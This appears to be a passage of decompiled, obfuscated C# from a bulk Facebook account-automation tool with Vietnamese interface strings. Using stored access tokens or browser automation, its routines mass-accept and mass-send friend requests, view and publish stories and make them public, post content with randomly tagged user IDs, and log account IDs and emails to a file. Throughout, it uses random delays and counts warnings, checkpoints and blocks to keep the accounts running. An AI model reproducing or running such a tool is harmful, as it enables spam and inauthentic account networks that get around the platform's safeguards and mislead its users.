					BF076D91.F51C9FAA("[aria-label^=\"Next \"]");
					tickCount = Environment.TickCount;
					continue;
				}
				break;
			}
		}
		catch
		{
		}
		BF076D91.method_49();
		return num;
	}

	private int method_83(int int_3, string AA2C0F36, A00DA00E BA071B29, GClass8 E9B7DDB5, string string_2)
	{
		int result = 0;
		try
		{
			List<string> list = E9B7DDB5.method_3("txtLinkStory");
			E9B7DDB5.method_5("ckbInteract");
			E9B7DDB5.method_1("typeReaction");
			E9B7DDB5.method_5("ckbComment");
			List<string> f297223D = E9B7DDB5.method_3("txtComment");
			GClass6.FF1E10BB(f297223D);
			for (int i = 0; i < list.Count; i++)
			{
				method_123(int_3, AA2C0F36 + GClass18.EB2AF72C("Đang") + $" {string_2} ({i + 1}/{list.Count})...");
				string text = list[i];
				BA071B29.method_14(text.Replace("https://www.facebook.com/", "https://m.facebook.com/"));
				string text2 = BA071B29.D817272A(8.0, new List<string> { "[data-sigil=\"m-stories-tap-overlay\"]", "[href=\"/help/?ref=404\"]" });
				if (!(text2 == "[data-sigil=\"m-stories-tap-overlay\"]"))
				{
					continue;
				}
				BA071B29.F51C9FAA("[data-sigil=\"m-stories-tap-overlay\"]");
				text = BA071B29.method_13();
				string text3 = GClass7.smethod_2(BA071B29);
				for (int j = 0; j < 300; j++)
				{
					if (BA071B29.method_28("[data-sigil=\"m-video-play-button playInlineVideo\"]", 3.0))
					{
						BA071B29.F51C9FAA("[data-sigil=\"m-video-play-button playInlineVideo\"]");
					}
					if (BA071B29.method_13() != text || text3 != GClass7.smethod_2(BA071B29))
					{
						break;
					}
					BA071B29.method_40(1.0);
				}
			}
			BA071B29.method_14("https://m.facebook.com/");
		}
		catch
		{
		}
		return result;
	}

	private int method_84(int F4AB7BA3, string string_2, A00DA00E B383D323, GClass8 gclass8_0, string string_3)
	{
		int result = 0;
		bool flag = false;
		try
		{
			string aF3E8FA = gclass8_0.method_1("txtPathAnh");
			List<string> list = GClass6.D32638B4(aF3E8FA);
			while (true)
			{
				B383D323.method_14("https://m.facebook.com/");
				B383D323.method_40(2.0);
				int num = B383D323.method_122();
				if (num == 1)
				{
					continue;
				}
				if (new List<int> { -3, -2, -1, 2 }.Contains(num))
				{
					break;
				}
				int num2 = B383D323.C3250D05();
				if (num2 == 1)
				{
					if (!flag)
					{
						flag = true;
						B383D323.method_48(1000);
						if (B383D323.B33FF529() == 1)
						{
							continue;
						}
					}
					B383D323.method_54();
				}
				string text = list[F4AB7BA3 % list.Count];
				if (num2 == 1)
				{
					B383D323.F8230124(text);
					break;
				}
				string text2 = method_132(F4AB7BA3, "cUid");
				string text3 = method_132(F4AB7BA3, "cEmail");
				string text4 = "#";
				text4 = B383D323.method_16("var link='#';var x=document.querySelector('#m-stories-owner-bucket');if(x.hasAttribute('data-href')) link=x.getAttribute('data-href'); link=link.split('?')[0]; return link").ToString();
				if ((text4 == "#" || text4 == "") && B383D323.method_28("#m-stories-production-input"))
				{
					B383D323.DF8C060A("#m-stories-production-input", text);
					B383D323.method_40(3.0);
					B383D323.F51C9FAA("[data-sigil=\"touchable m-stories-production-share-button\"]");
					B383D323.method_40(3.0);
					for (int i = 0; i < 10; i++)
					{
						text4 = B383D323.method_16("var link='#';var x=document.querySelector('#m-stories-owner-bucket');if(x.hasAttribute('data-href')) link=x.getAttribute('data-href'); link=link.split('?')[0]; return link").ToString();
						if (text4 != "" && text4 != "#")
						{
							break;
						}
						B383D323.method_40(3.0);
						B383D323.F49F5326();
					}
					if (text4 != "" && text4 != "#")
					{
						B383D323.method_14("https://m.facebook.com/stories/settings/");
						if (B383D323.method_28("[value=\"public\"]", 5.0))
						{
							B383D323.method_40(2.0);
							string text5 = B383D323.method_13();
							B383D323.method_16("document.querySelector('[value=\"public\"]').click()");
							B383D323.method_40(2.0);
							B383D323.method_16("document.querySelector('[data-sigil=\"touchable m-stories-privacy-selector-change-confirm\"]').click()");
							B383D323.method_40(2.0);
							B383D323.method_16("document.querySelector('[data-sigil=\"m-stories-settings-back-button\"]').click()");
							for (int j = 0; j < 10; j++)
							{
								if (!(B383D323.method_13() != text5))
								{
									B383D323.method_40(1.0);
									continue;
								}
								B383D323.method_40(3.0);
								break;
							}
						}
					}
				}
				text4 = ((text4 != "#") ? ("https://m.facebook.com" + text4) : "");
				File.AppendAllText("LinkStory.txt", text2 + "|" + text3 + "|" + text4 + "\r\n");
				break;
			}
		}
		catch
		{
		}
		if (flag)
		{
			B383D323.method_49();
		}
		return result;
	}

	public int E6003DB0(int int_3, string A8BB4533, A00DA00E D98C5CB0, GClass8 FEBAEF8B, string string_2)
	{
		int minValue = FEBAEF8B.method_4("nudSoLuongFrom");
		int num = FEBAEF8B.method_4("nudSoLuongTo");
		int fCAC748E = FEBAEF8B.method_4("nudDelayFrom");
		int e29F = FEBAEF8B.method_4("nudDelayTo");
		bool flag = FEBAEF8B.method_5("ckbChiKetBanTenCoDau");
		bool flag2 = FEBAEF8B.method_5("ckbOnlyAddFriendWithMutualFriends");
		int num2 = FEBAEF8B.method_4("nudTimesWarning", 5);
		bool flag3 = FEBAEF8B.method_5("ckbAddFriendApi");
		FEBAEF8B.method_4("cbbFacebookWeb", 3);
		int num3 = 0;
		int num4 = 0;
		try
		{
			int num5 = E638E032.random_0.Next(minValue, num + 1);
			if (flag3)
			{
				if (D98C5CB0.BBABFCAB.StartsWith("EAAAAU") && ADBF772A.smethod_7(D98C5CB0.String_5, D98C5CB0.BBABFCAB, D98C5CB0.EE932202(), D98C5CB0.String_9, D98C5CB0.Int32_1))
				{
					goto IL_0117;
				}
				D98C5CB0.BBABFCAB = D98C5CB0.D0A80490();
				if (!(D98C5CB0.BBABFCAB == ""))
				{
					A5325FBA(int_3, "cToken", D98C5CB0.BBABFCAB, "token");
					goto IL_0117;
				}
			}
			else
			{
				while (true)
				{
					IL_0691:
					D98C5CB0.method_14("https://www.facebook.com/friends/requests?locale=en_US");
					D98C5CB0.method_40(2.0);
					int num6 = D98C5CB0.method_122();
					if (num6 == 1)
					{
						continue;
					}
					if (!new List<int> { -3, -2, -1, 2 }.Contains(num6))
					{
						if (num5 == 0)
						{
							break;
						}
						string text = A8BB4533 + GClass18.EB2AF72C("Đang") + " " + string_2 + " ";
						switch (D98C5CB0.C3250D05())
						{
						case 2:
						{
							int num10 = 0;
							int num11 = -1;
							while (!E638E032.smethod_3())
							{
								num11++;
								if (num11 % 10 == 0)
								{
									num6 = D98C5CB0.method_122();
									if (num6 == 1)
									{
										goto IL_0691;
									}
									if (new List<int> { -3, -2, -1, 2 }.Contains(num6))
									{
										return -1;
									}
								}
								if (!D98C5CB0.method_28($"[data-sigil*=\"m-optimistic-response-root\"]|{num11}"))
								{
									if (num11 != 0 && num10 < 2)
									{
										num10++;
										D98C5CB0.method_14("https://m.facebook.com/friends/center/requests/all");
										D98C5CB0.method_41(2, 3);
										num11 = -1;
										continue;
									}
									break;
								}
								num3 = (D98C5CB0.method_115() ? (num3 + 1) : 0);
								if (num3 >= num2)
								{
									break;
								}
								if (D98C5CB0.method_30("button[data-sigil$=\"confirm-request\"]|" + num11))
								{
									D98C5CB0.method_40(1.0);
								}
								bool flag4 = true;
								if (flag)
								{
									string text4 = D98C5CB0.method_16("return document.querySelectorAll('[data-sigil*=\"m-optimistic-response-root\"] h3,[data-sigil*=\"m-optimistic-response-root\"] h1')[" + num11 + "].innerText").ToString();
									if (!GClass6.smethod_63(text4))
									{
										flag4 = false;
									}
								}
								if (flag4 && flag2)
								{
									string text5 = D98C5CB0.method_16("return document.querySelectorAll('[data-sigil=\"m-add-friend-source-replaceable\"]')[" + num11 + "].innerText").ToString();
									flag4 = GClass6.smethod_39(text5);
								}
								if (flag4)
								{
									num10 = 0;
									D98C5CB0.F51C9FAA($"[data-sigil$=\"confirm-request\"]|{num11}");
									num4++;
									method_123(int_3, A8BB4533 + GClass18.EB2AF72C("Đang") + $" {string_2} ({num4}/{num5})...");
									if (num4 >= num5)
									{
										break;
									}
									if (D98C5CB0.method_3())
									{
										return -2;
									}
									D6AECB1B(int_3, A8BB4533 + GClass18.EB2AF72C("Đang") + $" {string_2} ({num4}/{num5}), đợi {{time}}s...", fCAC748E, e29F);
								}
							}
							break;
						}
						case 1:
						{
							int tickCount2 = Environment.TickCount;
							int num12 = 300;
							int num13 = 0;
							num3 = 0;
							method_123(int_3, text + $"({num4 + 1}/{num5})...");
							while (Environment.TickCount - tickCount2 <= num12 * 1000 && !E638E032.smethod_3() && !D98C5CB0.method_3())
							{
								if (!D98C5CB0.method_13().Contains("facebook.com/friends/requests"))
								{
									D98C5CB0.method_14("https://www.facebook.com/friends/requests");
									num13 = 0;
								}
								if (D98C5CB0.method_115())
								{
									num3++;
									if (num3 >= num2)
									{
										break;
									}
								}
								num13++;
								string text6 = "//div[@data-visualcompletion]/a[@href and @role=\"link\"]";
								if (num13 > D98C5CB0.F9AC8B01(text6))
								{
									D98C5CB0.method_30("(" + text6 + ")[last()]");
									D98C5CB0.method_40(5.0);
									if (num13 > D98C5CB0.F9AC8B01(text6))
									{
										break;
									}
								}
								string text7 = $"({text6})[{num13}]";
								if (flag)
								{
									string text8 = D98C5CB0.B2906888(text7 + "//span[@id]");
									if (!GClass6.smethod_63(text8))
									{
										continue;
									}
								}
								if (flag2)
								{
									string input2 = D98C5CB0.B2906888(text7 + "//div[@aria-labelledby]");
									if (!Regex.IsMatch(input2, "^\\d"))
									{
										continue;
									}
								}
								if (D98C5CB0.method_19(text7 + "//div[not(@aria-disabled=\"true\") and @aria-label=\"Confirm\"]"))
								{
									num4++;
									D6AECB1B(int_3, text + $"({num4}/{num5}), đợi {{time}}s...", fCAC748E, e29F);
									if (num4 >= num5)
									{
										break;
									}
									method_123(int_3, text + $"({num4 + 1}/{num5})...");
									tickCount2 = Environment.TickCount;
								}
							}
							break;
						}
						case 3:
						{
							int tickCount = Environment.TickCount;
							int num7 = 300;
							int num8 = 0;
							num3 = 0;
							method_123(int_3, text + $"({num4 + 1}/{num5})...");
							while (Environment.TickCount - tickCount <= num7 * 1000 && !E638E032.smethod_3() && !D98C5CB0.method_3())
							{
								if (!D98C5CB0.method_13().Contains("facebook.com/friends/center/requests/"))
								{
									D98C5CB0.method_14("https://mbasic.facebook.com/friends/center/requests/all");
									num8 = 0;
								}
								num8++;
								if (D98C5CB0.method_115())
								{
									num3++;
									if (num3 >= num2)
									{
										break;
									}
								}
								int num9 = D98C5CB0.F9AC8B01("//*[@id=\"friends_center_main\"]//table[@role=\"presentation\"][.//a[contains(@href,\"confirm\")]]");
								if (num9 == 0)
								{
									break;
								}
								if (num8 > num9)
								{
									if (D98C5CB0.method_28("//*[@id=\"friends_center_main\"]//a[contains(@href,\"/friends/center/requests/all\")]"))
									{
										D98C5CB0.method_19("//*[@id=\"friends_center_main\"]//a[contains(@href,\"/friends/center/requests/all\")]");
										num8 = 0;
										continue;
									}
									break;
								}
								string text2 = $"(//*[@id=\"friends_center_main\"]//table[@role=\"presentation\"][.//a[contains(@href,\"confirm\")]])[{num8}]";
								if (flag)
								{
									string text3 = D98C5CB0.B2906888(text2 + "//a[contains(@href,\"friends/hovercard/mbasic/?uid\")]");
									if (!GClass6.smethod_63(text3))
									{
										continue;
									}
								}
								if (flag2)
								{
									string input = D98C5CB0.B2906888(text2 + "//div[contains(preceding-sibling::*/@href,\"/friends/hovercard/mbasic/?uid\") and not(child::*)]");
									if (!Regex.IsMatch(input, "\\d"))
									{
										continue;
									}
								}
								if (D98C5CB0.method_19(text2 + "//a[contains(@href,\"confirm\")]"))
								{
									num4++;
									D6AECB1B(int_3, text + $"({num4}/{num5}), đợi {{time}}s...", fCAC748E, e29F);
									if (num4 >= num5)
									{
										break;
									}
									method_123(int_3, text + $"({num4 + 1}/{num5})...");
									num8 = 0;
									tickCount = Environment.TickCount;
								}
								else
								{
									D98C5CB0.method_40(1.0);
								}
							}
							break;
						}
						}
						break;
					}
					return -1;
				}
			}
			goto end_IL_0088;
			IL_0117:
			method_123(int_3, A8BB4533 + GClass18.EB2AF72C("Đang") + " " + string_2 + ": Get uid...");
			List<string> list = new List<string>();
			if (!D98C5CB0.method_13().StartsWith("https://mbasic.facebook.com"))
			{
				D98C5CB0.method_14("https://mbasic.facebook.com/");
			}
			string text9 = "https://mbasic.facebook.com/friends/center/requests/all";
			do
			{
				string input3 = D98C5CB0.method_46(text9);
				MatchCollection matchCollection = Regex.Matches(input3, "friends/hovercard/mbasic/\\?uid=(\\d+)");
				foreach (Match item in matchCollection)
				{
					list.Add(item.Groups[1].Value);
				}
				method_123(int_3, A8BB4533 + GClass18.EB2AF72C("Đang") + $" {string_2}: Get uid({list.Count})...");
				if (list.Count >= num5)
				{
					break;
				}
				text9 = Regex.Match(input3, "href=\"(/friends/center/requests/all.*?)\"").Groups[1].Value;
				text9 = text9.Replace("&amp;", "&");
				if (text9 != "")
				{
					text9 = "https://mbasic.facebook.com" + text9;
				}
			}
			while (text9 != "");
			method_123(int_3, A8BB4533 + GClass18.EB2AF72C("Đang") + " " + string_2 + ": Accept friend...");
			for (int i = 0; i < list.Count; i++)
			{
				try
				{
					string text10 = list[i];
					switch (GClass6.A6980434($"AcceptFriendByToken('{D98C5CB0.BBABFCAB}','{text10}','{D98C5CB0.String_9}',{D98C5CB0.Int32_1})"))
					{
					default:
						num3++;
						if (num3 >= num2)
						{
							break;
						}
						continue;
					case "checkpoint":
						break;
					case "fb_blocked":
						D98C5CB0.Boolean_6 = true;
						break;
					case "true":
						num4++;
						if (num4 < num5)
						{
							D6AECB1B(int_3, A8BB4533 + GClass18.EB2AF72C("Đang") + $" {string_2} ({num4}/{num5}), đợi {{time}}s...", fCAC748E, e29F);
							num3 = 0;
						}
						continue;
					}
				}
				catch
				{
					continue;
				}
				break;
			}
			end_IL_0088:;
		}
		catch
		{
			num4 = -1;
		}
		return num4;
	}

	public int F10D7FAA(int CBBB4885, string string_2, A00DA00E D1247128, GClass8 gclass8_0, string string_3 = "")
	{
		List<string> list = gclass8_0.method_3("txtTuKhoa");
		int bA38C = gclass8_0.method_4("nudSoLuongFrom");
		int f6183B = gclass8_0.method_4("nudSoLuongTo");
		int fCAC748E = gclass8_0.method_4("nudDelayFrom");
		int e29F = gclass8_0.method_4("nudDelayTo");
		int num = 0;
		bool flag = false;
		try
		{
			string text = list.smethod_7();
			text = GClass6.C61F4EB9(text);
			int num2 = D1247128.D9AD2D17(bA38C, f6183B);
			while (true)
			{
				IL_0253:
				D1247128.method_14("https://mobile.facebook.com/search/people/?q=" + text + "&source=filter&isTrending=0");
				int num3 = D1247128.method_122();
				if (num3 == 1)
				{
					continue;
				}
				if (!new List<int> { -3, -2, -1, 2 }.Contains(num3))
				{
					if (num2 == 0)
					{
						break;
					}
					int num4 = D1247128.C3250D05();
					if (num4 == 1)
					{
						if (!flag)
						{
							flag = true;
							D1247128.method_48();
							if (D1247128.B33FF529() == 1)
							{
								continue;
							}
						}
						D1247128.method_54();
						D1247128.E49C4AB9(300, 0);
					}
					string text2 = ((num4 == 1) ? "div[aria-label=\"Add friend\" i]" : "[data-nt-switch-case*=\"CAN_REQUEST\"]:not([style])>button");
					int num5 = 0;
					for (int i = 0; i < num2 + 10; i++)
					{
						if (i % 5 == 1)
						{
							num3 = D1247128.method_122();
							if (num3 == 1)
							{
								goto IL_0253;
							}
							if (new List<int> { -3, -2, -1, 2 }.Contains(num3))
							{
								return -1;
							}
						}
						method_123(CBBB4885, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num + 1}/{num2})...");
						if (!D1247128.method_28(text2))
						{
							D1247128.F13AE93C(1000);
							if (!D1247128.method_28(text2))
							{
								break;
							}
						}
						D1247128.method_19(text2);
						num++;
						D6AECB1B(CBBB4885, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num}/{num2}), đợi {{time}}s...", fCAC748E, e29F);
						num5 = (D1247128.method_115() ? (num5 + 1) : 0);
						if (num5 >= 5 || num >= num2)
						{
							break;
						}
					}
					break;
				}
				return -1;
			}
		}
		catch
		{
			num = -1;
		}
		if (flag)
		{
			D1247128.method_49();
		}
		return num;
	}

	public int method_85(ref string string_2, int AA363082, string A10E2914, A00DA00E a00DA00E_0, GClass8 FEAC5A02, string string_3)
	{
		int bA38C = FEAC5A02.method_4("nudSoLuongFrom");
		int f6183B = FEAC5A02.method_4("nudSoLuongTo");
		int fCAC748E = FEAC5A02.method_4("nudDelayFrom");
		int e29F = FEAC5A02.method_4("nudDelayTo");
		int num = FEAC5A02.method_4("nudTimesWarning", 5);
		bool flag = FEAC5A02.method_5("ckbChiKetBanTenCoDau");
		bool flag2 = FEAC5A02.method_5("ckbOnlyAddFriendWithMutualFriends");
		int num2 = 0;
		int num3 = 0;
		bool flag3 = false;
		try
		{
			int num4 = a00DA00E_0.D9AD2D17(bA38C, f6183B);
			while (true)
			{
				a00DA00E_0.method_14("https://m.facebook.com/friends/center/suggestions/?mff_nav=1&ref=bookmarks?Location=en_US");
				a00DA00E_0.method_40(2.0);
				int num5 = a00DA00E_0.method_122();
				if (num5 == 1)
				{
					continue;
				}
				if (!new List<int> { -3, -2, -1, 2 }.Contains(num5))
				{
					if (num4 == 0)
					{
						break;
					}
					int num6 = a00DA00E_0.C3250D05();
					if (num6 == 1)
					{
						if (!flag3)
						{
							flag3 = true;
							a00DA00E_0.method_48();
							if (a00DA00E_0.B33FF529() == 1)
							{
								continue;
							}
						}
						a00DA00E_0.method_54();
						a00DA00E_0.E49C4AB9(300, 0);
						int tickCount = Environment.TickCount;
						int num7 = 30;
						while (true)
						{
							method_123(AA363082, A10E2914 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num3 + 1}/{num4})...");
							if (a00DA00E_0.method_3() || a00DA00E_0.method_4() || Environment.TickCount - tickCount >= num7 * 1000)
							{
								break;
							}
							string text = a00DA00E_0.D817272A(0.0, new List<string> { "//div[starts-with(translate(@aria-label, \"ABCDEFGHIJKLMNOPQRSTUVWXYZ\", \"abcdefghijklmnopqrstuvwxyz\"), \"add friend\") and not(parent::div[@aria-hidden=\"true\"])]" });
							string text2 = text;
							string text3 = text2;
							if (text3 == "//div[starts-with(translate(@aria-label, \"ABCDEFGHIJKLMNOPQRSTUVWXYZ\", \"abcdefghijklmnopqrstuvwxyz\"), \"add friend\") and not(parent::div[@aria-hidden=\"true\"])]")
							{
								if (a00DA00E_0.method_115())
								{
									num3--;
									num2++;
									if (num2 >= num)
									{
										break;
									}
								}
								else
								{
									num2 = 0;
									if (string_2 != "Yes")
									{
										string_2 = "Yes";
									}
									a00DA00E_0.method_19(text);
									D6AECB1B(AA363082, A10E2914 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num3 + 1}/{num4}), delay {{time}}s...", fCAC748E, e29F);
									num3++;
									if (num3 >= num4)
									{
										break;
									}
									tickCount = Environment.TickCount;
								}
							}
							a00DA00E_0.method_40(2.0);
						}
						break;
					}
					string_2 = "No";
					string text4 = "//*[contains(@data-sigil,\" m-add-friend\") and not(parent::*[@style=\"display: none;\"])]";
					int num8 = -1;
					while (true)
					{
						num8++;
						if (num8 % 5 == 1)
						{
							num5 = a00DA00E_0.method_122();
							if (num5 == 1)
							{
								break;
							}
							if (new List<int> { -3, -2, -1, 2 }.Contains(num5))
							{
								return -1;
							}
						}
						method_123(AA363082, A10E2914 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num3 + 1}/{num4})...");
						if (a00DA00E_0.method_28(text4))
						{
							goto IL_018a;
						}
						a00DA00E_0.F13AE93C(1000);
						if (a00DA00E_0.method_28(text4))
						{
							goto IL_018a;
						}
						goto end_IL_006e;
						IL_018a:
						if (string_2 != "Yes")
						{
							string_2 = "Yes";
						}
						bool flag4 = true;
						if (flag)
						{
							string text5 = a00DA00E_0.B2906888("[data-sigil=\"undoable-action\"] h3>a,[data-sigil=\"undoable-action\"] h1>a|" + num8);
							if (!GClass6.smethod_63(text5))
							{
								flag4 = false;
							}
						}
						if (flag4 && flag2)
						{
							string text6 = a00DA00E_0.B2906888("[data-sigil=\"m-add-friend-source-replaceable\"]|" + num8);
							flag4 = GClass6.smethod_39(text6);
						}
						if (flag4)
						{
							a00DA00E_0.method_19(text4);
							num3++;
							D6AECB1B(AA363082, A10E2914 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num3}/{num4}), đợi {{time}}s...", fCAC748E, e29F);
						}
						num2 = (a00DA00E_0.method_115() ? (num2 + 1) : 0);
						if (num2 < num && num3 < num4)
						{
							continue;
						}
						goto end_IL_006e;
					}
					continue;
				}
				return -1;
			}
			end_IL_006e:;
		}
		catch
		{
			num3 = -1;
		}
		if (flag3)
		{
			a00DA00E_0.method_49();
		}
		return num3;
	}

	public List<string> EAB8FD20(List<string> BC0244B9)
	{
		return BC0244B9.ToList();
	}

	private void A40A583A(string string_2)
	{
		DA036314.Invoke((MethodInvoker)delegate
		{
			if (!DA036314.Visible)
			{
				DA036314.Visible = true;
			}
		});
		lblTrangThai.Invoke((MethodInvoker)delegate
		{
			lblTrangThai.Text = string_2;
		});
	}

	private void method_86()
	{
		DA036314.Invoke((MethodInvoker)delegate
		{
			if (DA036314.Visible)
			{
				DA036314.Visible = false;
			}
		});
	}

	public int A4280CAC(int B2369888, string string_2, A00DA00E FCA119A4, GClass8 D89D1CA8, string string_3, string A72CA3A7)
	{
		int bA38C = D89D1CA8.method_4("nudSoLuongFrom", 1);
		int f6183B = D89D1CA8.method_4("nudSoLuongTo", 1);
		int fCAC748E = D89D1CA8.method_4("nudKhoangCachFrom");
		int e29F = D89D1CA8.method_4("nudKhoangCachTo");
		bool flag = D89D1CA8.method_5("ckbVanBan");
		bool flag2 = D89D1CA8.method_5("ckbUseBackground");
		bool flag3 = D89D1CA8.method_5("ckbAnh");
		string aF3E8FA = D89D1CA8.method_1("txtPathAnh");
		int minValue = D89D1CA8.method_4("nudSoLuongAnhFrom");
		int num = D89D1CA8.method_4("nudSoLuongAnhTo");
		bool flag4 = D89D1CA8.method_5("ckbVideo");
		bool flag5 = D89D1CA8.method_5("ckbTag");
		int num2 = D89D1CA8.method_4("typeUidTag");
		List<string> list = D89D1CA8.method_3("txtUidTag");
		int minValue2 = D89D1CA8.method_4("nudUidFrom");
		int num3 = D89D1CA8.method_4("nudUidTo");
		D89D1CA8.method_5("ckbUuTienMbasic");
		int num4 = 0;
		try
		{
			int num5 = FCA119A4.D9AD2D17(bA38C, f6183B);
			while (num4 < num5)
			{
				method_123(B2369888, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num4}/{num5})...");
				try
				{
					if (FCA119A4.method_3())
					{
						return -2;
					}
					if (flag5 && num2 == 0)
					{
						list = FCA119A4.method_52();
					}
					int num6;
					do
					{
						FCA119A4.method_14("https://mobile.facebook.com/profile.php");
						FCA119A4.method_40(2.0);
						num6 = FCA119A4.method_122();
					}
					while (num6 == 1);
					if (new List<int> { -3, -2, -1, 2 }.Contains(num6))
					{
						return -1;
					}
					int num7 = FCA119A4.C3250D05();
					if (num7 == 1)
					{
						break;
					}
					string item = "";
					lock (dictionary_10)
					{
						if (dictionary_10[A72CA3A7].Count == 0)
						{
							dictionary_10[A72CA3A7] = EAB8FD20(C9024008[A72CA3A7]);
						}
						item = dictionary_10[A72CA3A7][E638E032.random_0.Next(0, dictionary_10[A72CA3A7].Count)];
						dictionary_10[A72CA3A7].Remove(item);
					}
					item = GClass6.C61F4EB9(item);
					if (flag5)
					{
						string text = "";
						int num8 = E638E032.random_0.Next(minValue2, num3 + 1);
						for (int i = 0; i < num8; i++)
						{
							if (list.Count == 0)
							{
								break;
							}
							text = list[E638E032.random_0.Next(0, list.Count)];
							list.Remove(text);
							item = item + " @[" + text + ":]";
						}
					}
					List<string> list2 = new List<string>();
					List<string> list3 = GClass6.D32638B4(aF3E8FA);
					int num9 = E638E032.random_0.Next(minValue, num + 1);
					for (int j = 0; j < num9; j++)
					{
						if (list3.Count == 0)
						{
							break;
						}
						string item2 = list3.smethod_7();
						list2.Add(item2);
						list3.Remove(item2);
					}
					if (num7 == 2)
					{
						if (!FCA119A4.D70C0BB0(10, new string[2] { "[data-sigil=\"show_composer\"]", "#timelineBody > div > div > div > div:nth-child(2)" }))
						{
							break;
						}
						FCA119A4.method_40(2.0);
						if (FCA119A4.method_28("[data-sigil=\"touchable aaa_public\"]"))
						{
							FCA119A4.F51C9FAA("[data-sigil=\"touchable aaa_public\"]");
						}
						string text2 = FCA119A4.D817272A(10.0, new List<string> { "[data-sigil=\"composer-textarea m-textarea-input\"]", "[data-sigil=\"m-textarea-input composer-textarea\"]", "[data-sigil=\"m-textarea-input composer-placeholder-textarea\"]" });
						if (text2 == "")
						{
							continue;
						}
						if (!FCA119A4.method_28("input[value=\"300645083384735\"]"))
						{
							FCA119A4.method_40(1.0);
							if (FCA119A4.F51C9FAA("#m_composer_privacy_selector #m_privacy_button_text_id"))
							{
								if (FCA119A4.method_28("input[value=\"300645083384735\"]", 5.0))
								{
									FCA119A4.method_56();
									FCA119A4.method_40(1.0);
									FCA119A4.FB967934("input[value=\"300645083384735\"]");
									if (!FCA119A4.C497E611(3))
									{
										FCA119A4.method_16("document.querySelector('#m_composer_set_as_default_privacy_selector').checked=true;");
										FCA119A4.method_40(1.0);
										FCA119A4.F51C9FAA("#modalDialogView button[type=\"submit\"]");
										FCA119A4.method_40(1.0);
									}
								}
								else
								{
									FCA119A4.method_16("document.querySelector('[data-sigil=\"dialog-cancel-button\"]').click()");
								}
							}
						}
						if (flag && item.Trim() != "")
						{
							string text3 = FCA119A4.method_16("return document.title.split('-')[0]").ToString().Trim();
							string newValue = text3.Substring(text3.LastIndexOf(' ') + 1).Trim();
							item = item.Replace("[full_name]", text3);
							item = item.Replace("[name]", newValue);
							FCA119A4.D4AB1315(text2, item);
							FCA119A4.method_40(2.0);
							if (flag2 && !flag3 && !flag4)
							{
								int num10 = FCA119A4.F9AC8B01("#structured_composer_form div[aria-label]");
								if (num10 > 0)
								{
									FCA119A4.F51C9FAA("#structured_composer_form div[aria-label]|" + E638E032.random_0.Next(1, num10));
									FCA119A4.method_41(2, 3);
								}
							}
						}
						int num11 = 0;
						if (flag3)
						{
							for (int k = 0; k < list2.Count; k++)
							{
								if (FCA119A4.DF8C060A("#photo_input", list2[k]))
								{
									num11++;
								}
								GClass6.smethod_47(2.0);
							}
						}
						try
						{
							for (int l = 0; l < 120; l++)
							{
								if (Convert.ToInt32(FCA119A4.method_16("return (document.querySelectorAll('#structured_composer_form [role=\"presentation\"] img').length+'')").ToString()) >= num11 && FCA119A4.F9AC8B01("#structured_composer_form [role=\"presentation\"]>div") == FCA119A4.F9AC8B01("#structured_composer_form [role=\"presentation\"] img"))
								{
									break;
								}
								GClass6.smethod_47(1.0);
							}
						}
						catch
						{
						}
						for (int m = 0; m < 10; m++)
						{
							if (FCA119A4.method_16("return (document.querySelector('[data-sigil=\"touchable submit_composer\"]').value)").ToString() != "")
							{
								break;
							}
							FCA119A4.method_40(1.0);
						}
						string text4 = FCA119A4.D817272A(0.0, new List<string> { "#composer-main-view-id > div > div > div:nth-child(3) > div button", "[data-sigil=\"submit_composer\"]" });
						if (!(text4 != "") || !FCA119A4.F51C9FAA(text4))
						{
							continue;
						}
						FCA119A4.method_41(3, 5);
						for (int n = 0; n < 60; n++)
						{
							if (!FCA119A4.method_94())
							{
								try
								{
									GClass6.smethod_47(1.0);
									if (!Convert.ToBoolean(FCA119A4.method_16("var x='false'; if(document.querySelector('[data-sigil=\"inprogress\"]')!=null) x=(document.querySelector('[data-sigil=\"inprogress\"]').getAttribute('style')=='')+''; return x")))
									{
										break;
									}
								}
								catch
								{
									break;
								}
								continue;
							}
							return -4;
						}
						num4++;
						if (num4 < num5)
						{
							D6AECB1B(B2369888, string_2 + GClass18.EB2AF72C("Đang") + string.Format(" {0} ({1}/{2}), {3} {{time}}s...", string_3, num4, num5, GClass18.EB2AF72C("đợi")), fCAC748E, e29F);
							continue;
						}
						break;
					}
					if (FCA119A4.method_101(item, list2))
					{
						num4++;
						if (num4 < num5)
						{
							D6AECB1B(B2369888, string_2 + GClass18.EB2AF72C("Đang") + string.Format(" {0} ({1}/{2}), {3} {{time}}s...", string_3, num4, num5, GClass18.EB2AF72C("đợi")), fCAC748E, e29F);
							continue;
						}
						break;
					}
					continue;
				}
				catch
				{
					continue;
				}
			}
		}
		catch
		{
		}
		return num4;
	}

	public int CDB4A30A(int BE25F419, string string_2, A00DA00E a00DA00E_0, GClass8 gclass8_0, string D501A282 = "")
	{
		string text = "https://mobile.facebook.com/home.php";
		gclass8_0.method_6("link", text);
		return F92891B7(BE25F419, string_2, a00DA00E_0, gclass8_0, D501A282);
	}

	public int method_87(int int_3, string F6907E14, A00DA00E a00DA00E_0, GClass8 D13DB588, string string_2 = "")
	{
		string text = "https://mobile.facebook.com/profile.php";
		D13DB588.method_6("link", text);
		return F92891B7(int_3, F6907E14, a00DA00E_0, D13DB588, string_2);
	}

	public int AB1C6ABB(int int_3, string D185A23D, A00DA00E a00DA00E_0, GClass8 gclass8_0, string C2BB5900)
	{
		string text = "https://www.facebook.com/groups/feed/";
		gclass8_0.method_6("link", text);
		return F92891B7(int_3, D185A23D, a00DA00E_0, gclass8_0, C2BB5900);
	}

	public int method_88(int int_3, string D684939F, A00DA00E a00DA00E_0, GClass8 BF0FA302, string string_2)
	{
		List<string> list = BF0FA302.method_3("txtTuKhoa");
		string a = list[int_3 % list.Count];
		string text = "https://m.facebook.com/search/posts?q=" + GClass6.BE26A78F(a) + "&filters=eyJyZWNlbnRfcG9zdHM6MCI6IntcIm5hbWVcIjpcInJlY2VudF9wb3N0c1wiLFwiYXJnc1wiOlwiXCJ9In0%3D";
		if (BF0FA302.method_5("ckbPostAds"))
		{
